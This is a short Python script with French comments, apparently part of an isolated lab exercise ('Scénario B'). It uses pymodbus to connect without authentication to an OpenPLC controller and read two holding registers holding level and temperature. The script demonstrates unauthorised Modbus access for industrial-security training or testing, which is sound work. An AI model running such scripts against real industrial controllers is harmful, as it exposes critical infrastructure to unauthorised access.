# Scénario B : lecture Modbus TCP non autorisée depuis ZOUINE-TEST (lab isolé)
from pymodbus.client import ModbusTcpClient

TARGET_IP = "192.168.56.10"  # IP de la VM cible ZOUINE-OT (OpenPLC)
PORT = 502                   # Port standard Modbus TCP

# Connexion directe au PLC sans authentification
client = ModbusTcpClient(TARGET_IP, port=PORT)
if client.connect():
    print(f"[SCENARIO B] Connecte au PLC {TARGET_IP}:{PORT} depuis ZOUINE-TEST")
    # Lecture FC3 : 2 registres à partir de l'adresse 1024 (%MW0 et %MW1)
    res = client.read_holding_registers(address=1024, count=2)
    print("Registres lus (%MW0 Niveau, %MW1 Temp) :", res.registers)
    # Fermeture propre de la session TCP
    client.close()
else:
    print("Echec de connexion au PLC")
